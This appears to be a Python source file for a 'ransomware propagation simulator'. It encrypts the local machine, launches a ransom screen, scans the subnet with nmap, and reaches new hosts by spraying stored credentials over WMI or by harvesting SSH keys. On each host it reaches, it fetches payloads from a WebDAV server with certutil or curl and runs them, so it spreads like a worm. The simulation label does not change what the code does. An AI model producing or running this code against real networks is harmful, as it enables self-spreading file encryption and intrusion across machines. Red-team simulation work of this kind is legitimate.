import os
import sys
import time
import argparse
from ransomware_simulator import RansomwareSimulator
from nmap_scanner import NmapScanner
from wmi_exec import WmiExec
from ssh_exec import SshExec
from ssh_key_harvester import SshKeyHarvester
import json

def get_credentials(config_file="simulation_credentials.json"):
    """
    Loads credentials from a JSON config file.
    """
    try:
        with open(config_file, 'r') as f:
            data = json.load(f)
            return data.get("credentials", [])
    except FileNotFoundError:
        print(f"[-] Credentials file '{config_file}' not found.")
        print(f"[*] Please copy '{config_file}.example' to '{config_file}' and customize it for your environment.")
        return []
    except json.JSONDecodeError as e:
        print(f"[-] Error decoding credentials file '{config_file}': {e}")
        return []

def propagate(start_path, initial_host, webdav_url=None):
    """
    Main propagation logic.
    """
    # 1. Encrypt the local machine first
    print("[+] Starting ransomware simulation on local machine...")
    simulator = RansomwareSimulator()
    simulator.crypt_directory(start_path)
    print("[+] Local encryption phase complete.")

    # 2. Launch the ransomware screen
    try:
        if sys.platform == "win32":
            os.system("start pythonw ransomware_screen.py")
        else:
            os.system("python3 ransomware_screen.py &")
        print("[+] Ransomware screen launched.")
    except Exception as e:
        print(f"[-] Could not launch ransomware screen: {e}")


    # 3. Find and spread to other targets
    print("\n[+] Starting lateral movement phase...")
    scanner = NmapScanner()
    credentials = get_credentials()
    compromised_hosts = {initial_host}

    subnet = ".".join(initial_host.split('.')[:3]) + ".0/24"
    print(f"[*] Scanning for targets on {subnet}...")
    scan_results = scanner.scan(subnet, arguments='-p 22,445 --open')

    if not scan_results or 'scan' not in scan_results:
        print("[-] No potential targets found on the network.")
        return

    for host in scan_results['scan']:
        if host in compromised_hosts:
            continue

        print(f"\n[*] Attempting to compromise {host}...")

        # Determine target OS and attempt to spread
        if scan_results['scan'][host].get('tcp', {}).get(445, {}).get('state') == 'open':
            # Assume Windows
            for cred in credentials:
                try:
                    executor = WmiExec(host, cred['username'], cred['password'])
                    # Check if we can execute a simple command
                    output = executor.execute("whoami")
                    if output and "SMB Error" not in output:
                        print(f"[+] Successfully authenticated to Windows host {host} as {cred['username']}")
                        compromised_hosts.add(host)
                        deploy_and_execute_on_windows(executor, host, webdav_url)
                        break # Move to the next host
                except Exception as e:
                    print(f"[-] Failed to connect to Windows host {host} with user {cred['username']}: {e}")

        elif scan_results['scan'][host].get('tcp', {}).get(22, {}).get('state') == 'open':
            # Assume Linux - Use Key Harvester
            print("[+] Harvesting SSH keys and targets for advanced lateral movement...")
            harvester = SshKeyHarvester()
            ssh_targets = harvester.harvest()

            for target_host, info in ssh_targets.items():
                if target_host in compromised_hosts:
                    continue

                for key_file in info['keys']:
                    for user in info['users']:
                        try:
                            print(f"[*] Attempting Pass-the-Key to {user}@{target_host} with key {key_file}")
                            with SshExec(target_host, user, key_filename=key_file) as executor:
                                # Check for a successful connection by running a simple command
                                stdout, stderr = executor.execute("whoami")
                                if stdout.strip() == user:
                                    print(f"[+] Successfully authenticated to {user}@{target_host}")
                                    compromised_hosts.add(target_host)
                                    deploy_and_execute_on_linux(executor, target_host, webdav_url)
                                    break  # Move to the next key
                        except Exception as e:
                            print(f"[-] Failed to connect to {user}@{target_host}: {e}")
                    else:
                        continue
                    break

def deploy_and_execute_on_windows(executor, host, webdav_url):
    """
    Deploys and executes the ransomware on a Windows target.
    """
    print(f"[*] Deploying ransomware to Windows host: {host}")

    scripts = ["ransomware_simulator.py", "propagate_ransomware.py", "ransomware_screen.py", "ransomware_screen.tcss", "Invoke-Ransomware.ps1"]
    remote_dir = "C:\\Windows\\Temp"

    for script in scripts:
        url = f"{webdav_url.rstrip('/')}/payloads/{script}"
        remote_path = f"{remote_dir}\\{script}"
        download_command = f"certutil.exe -urlcache -split -f {url} {remote_path}"

        print(f"[*] Downloading {script} to {host}:{remote_path}")
        output = executor.execute(download_command)
        if "CertUtil: -URLCache command completed successfully" not in output:
            raise Exception(f"Failed to download {script}. Output: {output}")

    ps_args = f"--start-path C:\\Users --initial-host {host} --webdav-url {webdav_url}"
    exec_command = f"powershell.exe -ExecutionPolicy Bypass -File {remote_dir}\\Invoke-Ransomware.ps1 {ps_args}"
    print(f"[*] Executing ransomware on {host} via PowerShell wrapper.")
    executor.execute(exec_command)


def deploy_and_execute_on_linux(executor, host, webdav_url):
    """
    Deploys and executes the ransomware on a Linux target.
    """
    print(f"[*] Deploying ransomware to Linux host: {host}")

    scripts = ["ransomware_simulator.py", "propagate_ransomware.py", "ransomware_screen.py", "ransomware_screen.tcss"]
    remote_dir = "/tmp"

    for script in scripts:
        url = f"{webdav_url.rstrip('/')}/payloads/{script}"
        remote_path = f"{remote_dir}/{script}"
        download_command = f"curl -s -o {remote_path} {url}"

        print(f"[*] Downloading {script} to {host}:{remote_path}")
        stdout, stderr = executor.execute(download_command)
        if stderr:
            raise Exception(f"Failed to download {script}: {stderr}")

    exec_command = f"python3 {remote_dir}/propagate_ransomware.py --start-path /home --initial-host {host} --webdav-url {webdav_url}"
    print(f"[*] Executing ransomware on {host}")
    executor.execute(exec_command)


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description="Ransomware Propagation Simulator")
    parser.add_argument("--start-path", required=True, help="The directory to start encrypting from on the local machine.")
    parser.add_argument("--initial-host", required=True, help="The IP address of the host this script is running on.")
    parser.add_argument("--webdav-url", help="The URL of the WebDAV server for propagation.")
    args = parser.parse_args()

    propagate(args.start_path, args.initial_host, args.webdav_url)
